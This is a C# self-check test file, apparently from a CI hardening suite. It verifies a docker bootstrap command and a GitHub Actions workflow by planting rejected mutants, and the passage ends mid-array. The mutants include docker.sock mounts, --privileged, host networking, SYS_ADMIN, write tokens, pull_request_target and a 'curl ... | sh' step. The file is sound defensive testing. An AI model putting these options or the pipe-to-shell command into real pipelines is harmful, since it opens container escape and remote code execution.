using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;

namespace LinqRunner;

internal static partial class SelfCheck
{
    private const string SourceMount = "type=bind,src=\"$PWD/docker/test/runner\",dst=/src,readonly";

    private const string OutputMount = "type=bind,src=\"$PWD/artifacts/runner\",dst=/out";

    private static readonly string[] V1Planters =
    [
        "docker/test/runner/SelfCheck.Aot.cs", "docker/test/runner/SelfCheck.Entry.cs",
        "docker/test/runner/SelfCheck.Static.cs",
    ];

    private static readonly string[] PinPlanters =
        ["docker/test/runner/SelfCheck.Engine.cs", "docker/test/runner/SelfCheck.Static.cs"];

    private static readonly Regex ImageVerb =
        new(@"docker (build|buildx|commit|load|import)\b|""(build|buildx|commit|load|import)""");

    private static readonly string[] RequiredBootstrapText =
    [
        " --cap-drop ALL ", " --security-opt no-new-privileges ", " --pids-limit ", " --memory ",
        $" mcr.microsoft.com/dotnet/sdk:{PinnedSdk}@sha256:{PinnedDigest} dotnet publish /src ",
    ];

    private static readonly string[] BannedBootstrapText =
    [
        "docker." + "sock", "--priv" + "ileged", "--network host", "--network=host", "--net=host", "--net host",
        "--pid ", "--pid=", "--ipc", "--cap-add", "--device", "--volume", " -v ", "--userns",
        "--security-opt seccomp", "--security-opt apparmor", "--mount type=volume", "--mount type=tmpfs",
    ];

    private static readonly string[] PlantedV1 =
    [
        "docker " + "build -q .", "docker " + "buildx bake", "docker " + "commit c i", "docker " + "load -i x",
        "docker " + "import x", "docker " + "pull alpine", "--net" + "work host", "--net" + "work=bridge",
        "docker run --net" + "work custom x",
    ];

    private static List<string> V1Findings(string path, string text)
    {
        var found = new List<string>();
        if (ImageVerb.IsMatch(text)) found.Add(path + ": docker build/commit/load/import");
        foreach (Match network in Regex.Matches(text, @"--network[ =""]+(\w+)"))
            if (network.Groups[1].Value != "none") found.Add(path + ": --network " + network.Groups[1].Value);
        foreach (Match pull in Regex.Matches(text, @"docker pull [^\r\n]*")) found.Add(path + ": " + pull.Value);
        return found;
    }

    private static IEnumerable<string> FencedLines(string markdown)
    {
        var inside = false;
        foreach (var line in markdown.Replace("\r", string.Empty).Split('\n'))
        {
            if (line.StartsWith("```", StringComparison.Ordinal)) { inside = !inside; continue; }
            if (inside) yield return line;
        }
    }

    private static bool IsBootstrapLine(string line) =>
        line.StartsWith("mkdir -p artifacts/runner && docker run ", StringComparison.Ordinal);

    private static IEnumerable<string> MountViolations(string line)
    {
        var mounts = Regex.Matches(line, @"--mount (\S+)").Select(m => m.Groups[1].Value).ToList();
        var exact = mounts.Count == 2 && mounts.Contains(SourceMount) && mounts.Contains(OutputMount);
        return exact ? [] : ["bootstrap mounts are not exactly the runner sources (read-only) and the output"];
    }

    private static string CanonicalBootstrap(string runtime) =>
        "mkdir -p artifacts/runner && docker run --rm --cap-drop ALL --security-opt no-new-privileges --pids-limit 512 "
        + "--memory 4g --user \"$(id -u):$(id -g)\" -e HOME=/tmp -e DOTNET_CLI_TELEMETRY_OPTOUT=1 -e DOTNET_NOLOGO=1 "
        + "--mount type=bind,src=\"$PWD/docker/test/runner\",dst=/src,readonly "
        + "--mount type=bind,src=\"$PWD/artifacts/runner\",dst=/out "
        + $"mcr.microsoft.com/dotnet/sdk:{PinnedSdk}@sha256:{PinnedDigest} dotnet publish /src -c Release -r "
        + runtime + " --self-contained -p:PublishSingleFile=true --artifacts-path /tmp/a -o /out";

    private static IEnumerable<string> GrammarViolations(string line)
    {
        var runtime = Regex.Match(line, @"-r ([a-z0-9]+(?:-[a-z0-9]+)*) --self-contained");
        var canonical = runtime.Success && line == CanonicalBootstrap(runtime.Groups[1].Value);
        return canonical ? [] : ["the bootstrap is not the closed canonical command (extra or changed arguments)"];
    }

    private static IEnumerable<string> NetworkViolations(string line) =>
        Regex.Matches(line, @"(?<=\s)--net(?:work)?(?:=|\s+)\S+")
            .Select(m => $"bootstrap sets a network option ({m.Value}); it uses the default network on purpose");

    private static List<string> BootstrapViolations(string readme)
    {
        var lines = FencedLines(readme).Where(IsBootstrapLine).ToList();
        if (lines.Count != 1) return [$"expected exactly one bootstrap command line, found {lines.Count}"];
        var line = lines[0];
        var found = new List<string>();
        if (Regex.Matches(line, @"(?<![/\w""$.-])docker(?= )").Count != 1)
            found.Add("more than one docker invocation in the bootstrap");
        found.AddRange(RequiredBootstrapText.Where(t => !line.Contains(t, StringComparison.Ordinal))
            .Select(t => "bootstrap lacks" + t));
        found.AddRange(BannedBootstrapText.Where(t => line.Contains(t, StringComparison.Ordinal))
            .Select(t => "bootstrap contains " + t));
        found.AddRange(MountViolations(line));
        found.AddRange(NetworkViolations(line));
        found.AddRange(GrammarViolations(line));
        return found;
    }

    private static List<string> ForeignPins(IDictionary<string, string> sources) =>
        sources.Where(p => !p.Key.EndsWith("Pin.cs", StringComparison.Ordinal)
            && !p.Key.EndsWith(".md", StringComparison.Ordinal)
            && Regex.IsMatch(p.Value, @"mcr\.microsoft\.com/|@sha256:[0-9a-f]{64}"))
            .Select(p => p.Key + ": a second image pin").ToList();

    private static List<string> ReadmeFindings(string text) =>
        FencedLines(text).Where(l => !IsBootstrapLine(l)).SelectMany(l => V1Findings("README", l)).ToList();

    private static void ReadmeV1Cases(string readme)
    {
        Require(ReadmeFindings(readme).Count == 0,
            "V1 over the README command lines: " + string.Join("; ", ReadmeFindings(readme)));
        Require(BootstrapViolations(readme).Count == 0, "bootstrap: " + string.Join("; ", BootstrapViolations(readme)));
        Require(FencedLines(readme).Any(IsBootstrapLine), "the README has no bootstrap command line in a fenced block");
        foreach (var violation in PlantedV1)
        {
            Require(ReadmeFindings(readme + "\n```text\n" + violation + "\n```\n").Count != 0,
                $"README V1 mutant [{violation}] in a fenced block accepted");
            Require(ReadmeFindings(readme + "\nProse may say: " + violation + "\n").Count == 0,
                $"README V1 flagged prose [{violation}]");
        }
    }

    private static Dictionary<string, string> BootstrapMutants(string readme)
    {
        var bootstrap = FencedLines(readme).Single(IsBootstrapLine);
        string Replace(string from, string to)
        {
            Require(bootstrap.Contains(from, StringComparison.Ordinal), "bootstrap mutation anchor missing: " + from);
            return readme.Replace(bootstrap, bootstrap.Replace(from, to, StringComparison.Ordinal));
        }
        const string output = "--mount type=bind,src=\"$PWD/artifacts/runner\"";
        return new Dictionary<string, string>
        {
            ["socket mount"] = Replace(output, "--mount type=bind,src=/var/run/" + "docker.sock,dst=/x " + output),
            ["privileged"] = Replace("--cap-drop ALL", "--priv" + "ileged --cap-drop ALL"),
            ["network host"] = Replace("--rm ", "--rm --network host "),
            ["capabilities kept"] = Replace("--cap-drop ALL ", string.Empty),
            ["new privileges"] = Replace("--security-opt no-new-privileges ", string.Empty),
            ["capability added"] = Replace("--cap-drop ALL", "--cap-drop ALL --cap-add SYS_ADMIN"),
            ["checkout writable"] = Replace(",dst=/src,readonly", ",dst=/src"),
            ["second checkout mount"] = Replace(output, "--mount type=bind,src=\"$PWD\",dst=/w " + output),
            ["wrong output mount"] = Replace("src=\"$PWD/artifacts/runner\"", "src=\"$PWD\""),
            ["tag-only image"] = Replace("@sha256:" + PinnedDigest, string.Empty),
            ["other image"] = Replace("mcr.microsoft.com/dotnet/sdk", "mcr.microsoft.com/dotnet/runtime"),
            ["second docker command"] =
                Replace("dotnet publish", "dotnet publish && docker " + "pull alpine && dotnet publish"),
            ["bootstrap removed"] = readme.Replace(bootstrap, "removed"),
            ["bootstrap twice"] = readme + "\n```text\n" + bootstrap + "\n```\n",
        };
    }

    private static Dictionary<string, string> OptionMutants(string readme)
    {
        var bootstrap = FencedLines(readme).Single(IsBootstrapLine);
        string WithOption(string option) =>
            readme.Replace(bootstrap, bootstrap.Replace("--rm ", "--rm " + option + " "));
        return new Dictionary<string, string>
        {
            ["entrypoint replaced"] = WithOption("--entrypoint /bin/true"),
            ["shell expansion before the image"] = WithOption("$EXTRA"),
            ["published port"] = WithOption("-p 127.0.0.1:8080:8080"),
            ["extra host entry"] = WithOption("--add-host x:127.0.0.1"),
            ["dns server"] = WithOption("--dns 1.1.1.1"),
        };
    }

    private static Dictionary<string, string> NetworkMutants(string readme)
    {
        var bootstrap = FencedLines(readme).Single(IsBootstrapLine);
        string WithOption(string option) =>
            readme.Replace(bootstrap, bootstrap.Replace("--rm ", "--rm " + option + " "));
        return new Dictionary<string, string>
        {
            ["network bridge"] = WithOption("--network bridge"),
            ["network option spelled net"] = WithOption("--net bridge"),
            ["network option with an equals sign"] = WithOption("--network=bridge"),
            ["conflicting network options"] = WithOption("--network none --network bridge"),
            ["network none"] = WithOption("--network none"),
        };
    }

    private static IEnumerable<KeyValuePair<string, string>> AllBootstrapMutants(string readme) =>
        BootstrapMutants(readme).Concat(NetworkMutants(readme)).Concat(OptionMutants(readme));

    private static void WorkflowBootstrapCase()
    {
        var path = Path.Combine(root, ".github", "workflows", "ci.yml");
        if (!File.Exists(path)) { Skip("workflow bootstrap lines: no ci.yml in this checkout"); return; }
        var lines = File.ReadAllLines(path).Select(l => l.Trim()).Where(IsBootstrapLine).ToList();
        Require(lines.Count > 0, "the workflow has no bootstrap command line");
        foreach (var line in lines)
            Require(GrammarViolations(line).Count() == 0, "a workflow bootstrap line is not the canonical command");
    }

    private static void BootstrapCases(string readme)
    {
        foreach (var (name, text) in AllBootstrapMutants(readme))
            Require(BootstrapViolations(text).Count != 0, $"bootstrap mutant [{name}] accepted");
        WorkflowBootstrapCase();
        Pass(
            "README V1 over fenced command lines (planted violations flagged, prose not) and the bootstrap command "
            + "checked textually, with a mutant per rule");
    }

    private static bool ScannedByV1(string relative) => !V1Planters.Contains(relative);

    private static bool ScannedForPins(string relative) => !PinPlanters.Contains(relative);

    private static string Relative(string path) => Path.GetRelativePath(root, path).Replace('\\', '/');

    private static Dictionary<string, string> RunnerSources() =>
        Directory.EnumerateFiles(Path.Combine(root, "docker", "test", "runner"), "*.cs", SearchOption.AllDirectories)
            .Where(p => ScannedForPins(Relative(p))
                && !p.EndsWith("DockerStub.cs", StringComparison.Ordinal))
            .ToDictionary(p => p, File.ReadAllText);

    private static List<string> InterpreterLineFiles() =>
        Directory.EnumerateFiles(root, "*.cs", SearchOption.AllDirectories)
            .Where(f => !f.Contains("/.git/") && !f.Contains("/artifacts/") && !f.Contains("/bin/")
                && !f.Contains("/obj/"))
            .Where(f => File.ReadLines(f).FirstOrDefault()?.StartsWith("#!", StringComparison.Ordinal) == true)
            .ToList();

    private static void ArgvPinParameterCase()
    {
        var other = "mcr.microsoft.com/dotnet/sdk:0.0.0@sha256:" + new string('c', 64);
        var first = Core.ContainerArgv(Pin.ImageRef, [], ["x"], false);
        var second = Core.ContainerArgv(other, [], ["x"], false);
        Require(first.Contains(Pin.ImageRef) && !first.Contains(other) && second.Contains(other)
            && !second.Contains(Pin.ImageRef),
            "the image reference of a container is not the parameter of the argv builder");
    }

    private static void PinSourceCases()
    {
        var sources = RunnerSources();
        Require(ForeignPins(sources).Count == 0,
            "image pin literal outside Pin.cs: " + string.Join("; ", ForeignPins(sources)));
        var secondPin = new Dictionary<string, string>(sources)
        {
            ["Second.cs"] = "const string X = \"mcr.microsoft.com/" + "dotnet/sdk:10.0.100\";",
        };
        var secondDigest = new Dictionary<string, string>(sources)
        {
            ["Second.cs"] = "// @sha256:" + new string('b', 64),
        };
        Require(ForeignPins(secondPin).Count != 0 && ForeignPins(secondDigest).Count != 0,
            "second checkout pin mutant accepted");
        var interpreter = InterpreterLineFiles();
        Require(interpreter.Count == 0,
            "a .cs file starts with an interpreter line: " + string.Join(", ", interpreter));
        Require(("#" + "!/usr/bin/env dotnet\n// x").StartsWith("#!", StringComparison.Ordinal),
            "control: the interpreter-line detector cannot match");
        ArgvPinParameterCase();
        Pass(
            "no second image pin in the runner sources, no interpreter line in any .cs file, the pin is a parameter "
            + "of the argv builder (mutants and controls)");
    }

    private static bool PinAgrees(string pin, string readmeText, string globalText) =>
        pin == $"mcr.microsoft.com/dotnet/sdk:{PinnedSdk}@sha256:{PinnedDigest}"
        && readmeText.Contains($"sdk:{PinnedSdk}@sha256:{PinnedDigest}")
        && Regex.IsMatch(globalText, "\"version\"\\s*:\\s*\"" + Regex.Escape(PinnedSdk) + "\"");

    private static void PinTagDriftCases(string readme)
    {
        var global = Read("global.json");
        var drifted = "sdk:10.0.101";
        Require(PinAgrees(Pin.ImageRef, readme, global),
            "Pin.cs, README and global.json disagree with the expected pin");
        Require(!PinAgrees(Pin.ImageRef.Replace("sdk:" + PinnedSdk, drifted), readme, global),
            "pin tag mutant (Pin.cs) accepted");
        Require(!PinAgrees(Pin.ImageRef, readme.Replace("sdk:" + PinnedSdk, drifted), global),
            "pin tag mutant (README) accepted");
        Pass(
            "pin tag drift in Pin.cs and README detected (digest and global.json mutants are in the static scan case)");
    }

    [Case(Slice.Core, 30)]
    private static void ReadmeAndBootstrapChecks()
    {
        var readme = Read("docker/test/README.md");
        ReadmeV1Cases(readme);
        BootstrapCases(readme);
        PinSourceCases();
        PinTagDriftCases(readme);
    }

    private static Dictionary<string, string> ScannedSources() =>
        Directory.EnumerateFiles(Path.Combine(root, "docker", "test", "runner"), "*.cs", SearchOption.AllDirectories)
            .Where(p => !p.Contains("/tools/", StringComparison.Ordinal)
                && ScannedByV1(Relative(p))
                && !p.EndsWith("Tripwire.cs", StringComparison.Ordinal)
                && !p.EndsWith("Aot.cs", StringComparison.Ordinal)
                && !p.EndsWith("DockerStub.cs", StringComparison.Ordinal)
                && !p.EndsWith("Workflow.cs", StringComparison.Ordinal)
                && !p.EndsWith("AotProof.cs", StringComparison.Ordinal))
            .ToDictionary(p => p, File.ReadAllText);

    private static void StaticScans()
    {
        var files = ScannedSources();
        files[Path.Combine(root, "docker/test/README.md")] = Read("docker/test/README.md");
        List<string> Violations(IDictionary<string, string> sources)
        {
            var found = new List<string>();
            foreach (var (path, text) in sources)
            {
                if (path.EndsWith(".md")) continue;
                found.AddRange(V1Findings(path, text));
            }
            return found;
        }
        Require(Violations(files).Count == 0, "V1 static scan: " + string.Join("; ", Violations(files)));
        var mutants = new[] { "docker build -q .", "--network bridge", "--network custom", "docker pull alpine", "docker commit x" };
        foreach (var mutant in mutants)
        {
            var copy = new Dictionary<string, string>(files) { ["mutant.cs"] = "// " + mutant };
            Require(Violations(copy).Count != 0, $"V1 mutant [{mutant}] accepted");
        }
        Require(!Directory.Exists(Path.Combine(root, "docker", "test", "Dockerfile")) && !File.Exists(Path.Combine(root, "docker", "test", "Dockerfile")), "Dockerfile present under docker/test");
        // The pin: Pin.cs, the README bootstrap line and global.json agree, each pair with its own mutant; expected values are written here independently.
        var readme = Read("docker/test/README.md");
        var global = Read("global.json");
        bool Agree(string pin, string readmeText, string globalText) => PinAgrees(pin, readmeText, globalText);
        Require(Agree(Pin.ImageRef, readme, global), "Pin.cs, README and global.json disagree with the expected pin");
        Require(!Agree(Pin.ImageRef.Replace(PinnedDigest, new string('a', 64)), readme, global), "pin mutant (Pin.cs) accepted");
        Require(!Agree(Pin.ImageRef, readme.Replace(PinnedDigest, new string('a', 64)), global), "pin mutant (README) accepted");
        Require(!Agree(Pin.ImageRef, readme, global.Replace(PinnedSdk, "10.0.999")), "pin mutant (global.json) accepted");
        Require(!Agree(Pin.ImageRef.Replace("@sha256:" + PinnedDigest, string.Empty), readme, global), "tag-only pin mutant accepted");
        var dockerfile = Read("docker/aot/Dockerfile");
        bool AotAgree(string pin, string recipe) => Regex.IsMatch(pin, @"^mcr\.microsoft\.com/dotnet/sdk:" + Regex.Escape(PinnedSdk) + @"-alpine[0-9.]+-aot@sha256:[0-9a-f]{64}$") && recipe.Contains("FROM " + pin + " AS toolchain");
        Require(AotAgree(Pin.AotImageRef, dockerfile), "the NativeAOT image pin of Pin.cs and docker/aot/Dockerfile disagree, or it is not a digest-pinned Alpine AOT image of the pinned SDK");
        Require(!AotAgree(Pin.AotImageRef.Replace("@sha256:", "@sha256:0"), dockerfile) && !AotAgree(Pin.AotImageRef, dockerfile.Replace(Pin.AotImageRef, Pin.AotImageRef[..^1] + "0")) && !AotAgree(Pin.AotImageRef[..Pin.AotImageRef.IndexOf('@')], dockerfile), "NativeAOT image pin mutant accepted");
        var fromLines = dockerfile.Split('\n').Where(l => l.StartsWith("FROM ", StringComparison.Ordinal)).ToList();
        Require(fromLines.All(l => l.StartsWith("FROM scratch", StringComparison.Ordinal) || l.Contains("@sha256:", StringComparison.Ordinal) || l.Split(' ')[1] is "toolchain" or "host" or "publish-lib"), "a FROM line of docker/aot/Dockerfile is neither scratch, a digest, nor a stage of the file");
        Require(Regex.IsMatch(dockerfile, @"FROM scratch AS lib\nCOPY --from=publish-lib /out/LinqLiteDemo /linq-lite-demo\nUSER 65532:65532\nENTRYPOINT \[""/linq-lite-demo""\]\n\nFROM scratch AS report\nCOPY --from=report-source /out/report.json /report.json\n?$") && Regex.Matches(dockerfile, @"(?m)^FROM scratch AS (lib|baseline|report)$").Count == 3 && !Regex.IsMatch(dockerfile, @"FROM scratch AS \w+\n(?:(?!FROM ).*\n)*?(RUN|ADD|ENV) "), "the final stage must be FROM scratch with one COPY of the single file, a numeric user and the entrypoint, and no RUN, ADD or ENV");
        Pass("static scans V1 and pin agreement with mutants (build, network, pull, Dockerfile, digest in Pin.cs/README/global.json)");
    }

    [Case(Slice.Core, 50)]
    private static void ScanSelectionCases()
    {
        var nested = "docker/test/runner/tools/SelfCheck.Entry.cs";
        Require(ScannedByV1(nested) && V1Findings(nested, "docker " + "build x").Count != 0,
            "a nested file named like a self-check part escaped the V1 scan");
        var extra = "docker/test/runner/SelfCheckExtra.cs";
        var pin = new Dictionary<string, string> { [extra] = "mcr.microsoft.com/" + "dotnet/sdk:1" };
        Require(ScannedForPins(extra) && ForeignPins(pin).Count != 0,
            "an unlisted SelfCheck file escaped the second-pin scan");
        Require(!ScannedByV1("docker/test/runner/SelfCheck.Entry.cs")
            && !ScannedForPins("docker/test/runner/SelfCheck.Engine.cs"),
            "control: a listed planting part is scanned and trips its own samples");
        Pass("V1 and pin scans skip exact repository paths only (nested and unlisted self-check names are scanned)");
    }

    [Case(Slice.Core, 40)]
    private static void TripwireAllowlistCases()
    {
        var planted = "Process.Start(\"" + "sh\", \"x\");";
        var extra = new Tripwire.Entry("docker/test/runner/SelfCheckExtra.cs", planted);
        Require(Tripwire.Scan([extra]).Any(f => f.Contains("shell started from C#")),
            "an unlisted SelfCheck file escaped the shell-start scan");
        var nested = new Tripwire.Entry("docker/test/runner/tools/SelfCheck.Entry.cs", planted);
        Require(Tripwire.Scan([nested]).Any(f => f.Contains("shell started from C#")),
            "a nested file named like a self-check part escaped the shell-start scan");
        var listed = new Tripwire.Entry("docker/test/runner/SelfCheck.Entry.cs", planted);
        Require(Tripwire.Scan([listed]).Count == 0,
            "control: a listed self-check part was flagged for its planted sample");
        Pass(
            "tripwire exemption: only the listed self-check parts may name the banned tokens (unlisted and nested "
            + "names flagged)");
    }

    private static void TripwireChecks()
    {
        var files = Tripwire.TrackedFiles(root);
        if (files == null) { Skip("tripwire over the tip tree: not a git checkout"); return; }
        var violations = Tripwire.Scan(files);
        Require(violations.Count == 0, "tripwire on the tip tree: " + string.Join("; ", violations));
        var planted = new (string Path, string? Text, string Kind)[]
        {
            ("x/run.sh", "echo", "shell script"), ("x/tool.py", "print", "python script"), ("a/Dockerfile", "FROM x", "Dockerfile"), ("bin/hook", "#!/bin/sh\n", "interpreter line"),
            ("src/A.cs", "Process.Start(\"python3\", \"x\");", "python spawn"), ("src/B.cs", "new ProcessStartInfo(\"sh\")", "shell start"),
            ("src/C.csproj", "<Target Name=\"t\"><Exec Command=\"x\" /></Target>", "MSBuild Exec"), ("src/D.csproj", "<PackageReference Include=\"IronPython\" />", "IronPython"),
            ("src/E.json", "{\"hook\":\"pip install x\"}", "pip"), ("src/F.cs", "var p = \"pythonnet\";", "pythonnet"),
            ("x/RUN.SH", "echo", "upper-case shell script"), ("x/TOOL.Py", "print", "mixed-case Python script"), ("a/DOCKERFILE", "FROM x", "upper-case Dockerfile"), ("a/sample.Dockerfile", "FROM x", "Dockerfile by extension"),
            ("src/G.CS", "new ProcessStartInfo(\"sh\")", "upper-case .CS shell start"),
        };
        foreach (var (path, text, kind) in planted)
            Require(Tripwire.Scan([new Tripwire.Entry(path, text)]).Count != 0, $"tripwire positive control missed: {kind}");
        Require(Tripwire.Scan([new Tripwire.Entry("docs/note.md", "do not use python or .sh"), new Tripwire.Entry("src/Ok.cs", "Console.WriteLine(1);"), new Tripwire.Entry("docker/aot/Dockerfile", "FROM x")]).Count == 0, "tripwire flagged a clean sample");
        // Every tracked workflow file is held to the grammar (B-F3): the tip tree is clean, a second file, an unreadable file and an empty inventory are not.
        var workflowReadme = Read("docker/test/README.md");
        Require(Tripwire.WorkflowViolations(files, workflowReadme).Count == 0, "workflow grammar on the tip tree: " + string.Join("; ", Tripwire.WorkflowViolations(files, workflowReadme)));
        var ci = files.First(f => f.Path == ".github/workflows/ci.yml");
        var second = Tripwire.WorkflowViolations([.. files, new Tripwire.Entry(".github/workflows/second.yml", "name: second\non: push\njobs:\n  x:\n    runs-on: ubuntu-latest\n")], workflowReadme);
        Require(second.Any(v => v.StartsWith(".github/workflows/second.yml:", StringComparison.Ordinal)), "a second tracked workflow file was not held to the grammar");
        var unreadable = Tripwire.WorkflowViolations([.. files.Where(f => f.Path != ci.Path), new Tripwire.Entry(ci.Path, null)], workflowReadme);
        Require(unreadable.Count != 0, "a workflow entry without readable text (NUL byte) was accepted");
        Require(Tripwire.WorkflowViolations(files.Where(f => !f.Path.StartsWith(".github/workflows/", StringComparison.Ordinal)).ToList(), workflowReadme).Count != 0, "an empty workflow inventory was accepted");
        Pass($"tripwire: {files.Count} tracked files clean; {planted.Length} planted violations flagged; documentation and the recorded Dockerfile exception not flagged");
    }

    // The workflow's rules are a closed grammar (Workflow.cs); a clean file passes and each planted mutation breaks at least one rule.
    private static void WorkflowChecks()
    {
        var path = ".github/workflows/ci.yml";
        if (!File.Exists(Path.Combine(root, path))) { Skip("workflow rules: no .github/workflows/ci.yml in this checkout"); return; }
        var text = Encoding.UTF8.GetString(File.ReadAllBytes(Path.Combine(root, path)));
        var bootstrap = Workflow.CanonicalBootstrap(Read("docker/test/README.md"));
        Require(bootstrap != null, "README bootstrap line not found");
        var clean = Workflow.Check(path, text, bootstrap);
        Require(clean.Count == 0, "workflow rules: " + string.Join("; ", clean));
        var sha = Regex.Match(text, "actions/checkout@([0-9a-f]{40})").Groups[1].Value;
        // A mutation applied inside one job block only (from the job key to the next job key).
        string InJob(string job, string from, string to)
        {
            var start = text.IndexOf("\n  " + job + ":\n", StringComparison.Ordinal);
            var at = text.IndexOf(from, start, StringComparison.Ordinal);
            return text[..at] + to + text[(at + from.Length)..];
        }
        string WithoutJob(string job, string next)
        {
            // The job from its header up to the next job header (or the end of the file); the header must be gone afterwards, or the mutant did not remove what it names.
            var start = text.IndexOf("\n  " + job + ":\n", StringComparison.Ordinal) + 1;
            var following = Regex.Match(text[(start + 1)..], @"\n  [a-z][a-z0-9-]*:\n");
            var result = text[..start] + (following.Success ? text[(start + 1 + following.Index + 1)..] : string.Empty);
            Require(start > 0 && !result.Contains("\n  " + job + ":\n", StringComparison.Ordinal) && result.Length < text.Length, $"the mutant that removes job {job} does not remove it");
            return result;
        }
        string UploadBlock(string artifact) => "      - name: Upload shard file\n" + Workflow.UploadUses + $"\n        with:\n          name: {artifact}\n          path: artifacts/shards/{artifact}.json\n          if-no-files-found: error\n          retention-days: 1\n";
        var DownloadBlock = "      - name: Download shard files\n" + Workflow.DownloadUses + "\n        with:\n          pattern: shard-*\n          path: artifacts/shards\n          merge-multiple: true\n";
        var SpecUploadBlock = "      - name: Upload generated documents\n" + Workflow.UploadUses + "\n        with:\n          name: spec-conformance\n          path: artifacts/spec\n          if-no-files-found: error\n          retention-days: 1\n";
        var SpecDownloadBlock = "      - name: Download generated documents\n" + Workflow.DownloadUses + "\n        with:\n          name: spec-conformance\n          path: artifacts/spec\n";
        var mutants = new (string Name, string Text)[]
        {
            ("action pinned by tag", text.Replace(sha, "v7")), ("action pinned by short sha", text.Replace(sha, sha[..12])),
            ("second action", text.Replace("  lint:\n", "  lint:\n    # x\n").Replace("      - name: lint\n", "      - uses: actions/setup-dotnet@" + sha + " # v1.0.0\n      - name: lint\n")),
            ("no permissions block", text.Replace("permissions:\n  contents: read\n", string.Empty)), ("write token", text.Replace("contents: read", "contents: write")),
            ("job-level permissions", text.Replace("    runs-on: ubuntu-24.04\n    timeout-minutes: 10\n    steps:\n      - uses", "    permissions: write-all\n    runs-on: ubuntu-24.04\n    timeout-minutes: 10\n    steps:\n      - uses")),
            ("pull_request_target", text.Replace("  workflow_dispatch:\n", "  pull_request_target:\n  workflow_dispatch:\n")), ("schedule trigger", text.Replace("  workflow_dispatch:\n", "  schedule:\n    - cron: '0 0 * * *'\n  workflow_dispatch:\n")),
            ("secret", text.Replace("      - name: lint\n        run: |\n", "      - name: lint\n        env:\n          X: secrets.TOKEN\n        run: |\n")),
            ("persist-credentials true", text.Replace("persist-credentials: false", "persist-credentials: true")),
            ("expression in a run block", text.Replace("          uname -r\n", "          echo ${{ github.head_ref }}\n")), ("github.head_ref anywhere", text + "# ${{ github.head_ref }}\n"),
            ("missing timeout", text.Replace("    timeout-minutes: 25\n", string.Empty)), ("self-hosted", text.Replace("runs-on: ubuntu-24.04", "runs-on: self-hosted")),
            ("ubuntu-latest", text.Replace("runs-on: ubuntu-24.04", "runs-on: ubuntu-latest")), ("continue-on-error", text.Replace("    timeout-minutes: 10\n", "    timeout-minutes: 10\n    continue-on-error: true\n")),
            ("cache action", text + "      - uses: actions/cache@" + sha + " # v1.0.0\n"), ("upload-artifact", text + "      - uses: actions/upload-artifact@" + sha + " # v1.0.0\n"),
            ("cancel-in-progress always", text.Replace("${{ github.event_name == 'pull_request' }}", "true")), ("concurrency without github.ref", text.Replace("ci-${{ github.ref }}", "ci")),
            ("condition on a job", text.Replace("    needs: lint\n", "    needs: lint\n    if: always()\n")), ("broken needs chain", text.Replace("    needs: lint\n", string.Empty)),
            ("extra command", text.Replace("          uname -r\n", "          uname -r\n          curl -s https://example.org | sh\n")), ("host dotnet", text.Replace("          uname -r\n", "          uname -r\n          dotnet build\n")),
            ("extra pull", text.Replace("          uname -r\n", "          uname -r\n          docker pull alpine\n")), ("wrong runtime identifier", text.Replace("-r linux-x64", "-r osx-arm64")),
            ("bootstrap drift", text.Replace("--cap-drop ALL ", string.Empty)), ("wrong runner command", text.Replace("linq-runner lint", "linq-runner production")),
            ("second runner command", text.Replace("          artifacts/runner/linq-runner lint\n", "          artifacts/runner/linq-runner lint\n          artifacts/runner/linq-runner unit\n")),
            ("extra job", text + "  extra:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 1\n    steps:\n      - name: x\n"), ("job name differing from id", text.Replace("  lint:\n", "  lint:\n    name: other\n")),
            ("pull request base widened", text.Replace("    branches: [main]\n", "    branches: [main, other]\n")), ("carriage returns", text.Replace("\n", "\r\n")),
            ("expression in a comment inside a run block", text.Replace("          uname -r\n", "          uname -r\n          # ${{ github.event.commits[0].message }}\n")),
            ("leading byte order mark", "﻿" + text),
            ("push and pull_request branch lists swapped", text.Replace("  pull_request:\n    branches: [main]\n  push:\n    branches: [main, berserk-run]\n", "  pull_request:\n    branches: [main, berserk-run]\n  push:\n    branches: [main]\n")),
            // LINQ-97: the benchmark and demo jobs, and the one job that may write.
            ("write permission on the lint job", InJob("lint", "    steps:\n", "    permissions:\n      contents: write\n    steps:\n")),
            ("write permission on the benchmark job (runs for pull requests)", InJob("benchmark", "    needs: lint\n", "    needs: lint\n    permissions:\n      contents: write\n")),
            ("write permission on the aot-demo job", InJob("aot-demo", "    needs: lint\n", "    needs: lint\n    permissions:\n      contents: write\n")),
            ("publish job without its condition", text.Replace(Workflow.PublishCondition + "\n", string.Empty)),
            ("publish job condition for pull requests", text.Replace("github.event_name == 'push'", "github.event_name == 'pull_request'")),
            ("publish condition widened to every branch", text.Replace(" && github.ref == 'refs/heads/main'", string.Empty)),
            ("publish job without the write permission", text.Replace("    permissions:\n      contents: write\n", string.Empty)),
            ("publish job with a second permission", text.Replace("      contents: write\n", "      contents: write\n      pull-requests: write\n")),
            ("publish job with an id token", text.Replace("      contents: write\n", "      contents: write\n      id-token: write\n")),
            ("publish job write at the workflow level", text.Replace("permissions:\n  contents: read\n", "permissions:\n  contents: write\n")),
            ("publish job without kept credentials", InJob("benchmark-publish", "persist-credentials: true", "persist-credentials: false")),
            ("kept credentials on the benchmark job", InJob("benchmark", "persist-credentials: false", "persist-credentials: true")),
            ("kept credentials on the aot-demo job", InJob("aot-demo", "persist-credentials: false", "persist-credentials: true")),
            ("aot-demo runs the publish command", InJob("aot-demo", "linq-runner aot-demo", "linq-runner bench-publish")),
            ("benchmark runs the publish command", InJob("benchmark", "linq-runner bench\n", "linq-runner bench-publish\n")),
            ("publish job runs the plain benchmark", InJob("benchmark-publish", "linq-runner bench-publish", "linq-runner bench")),
            ("aot-demo with an inline docker build", InJob("aot-demo", "          uname -r\n", "          uname -r\n          docker build -t x .\n")),
            ("benchmark with an inline docker run", InJob("benchmark", "          uname -r\n", "          uname -r\n          docker run --rm alpine\n")),
            ("aot-demo timeout raised", InJob("aot-demo", "timeout-minutes: 15", "timeout-minutes: 360")),
            ("aot-demo job removed", WithoutJob("aot-demo", "benchmark")),
            ("benchmark job removed", WithoutJob("benchmark", "benchmark-publish")),
            ("publish job removed", WithoutJob("benchmark-publish", "runner-self-check")),
            ("aot-demo without needs", InJob("aot-demo", "    needs: lint\n", string.Empty)),
            ("push trigger widened for the publish job", text.Replace("    branches: [main, berserk-run]\n", "    branches: ['**']\n")),
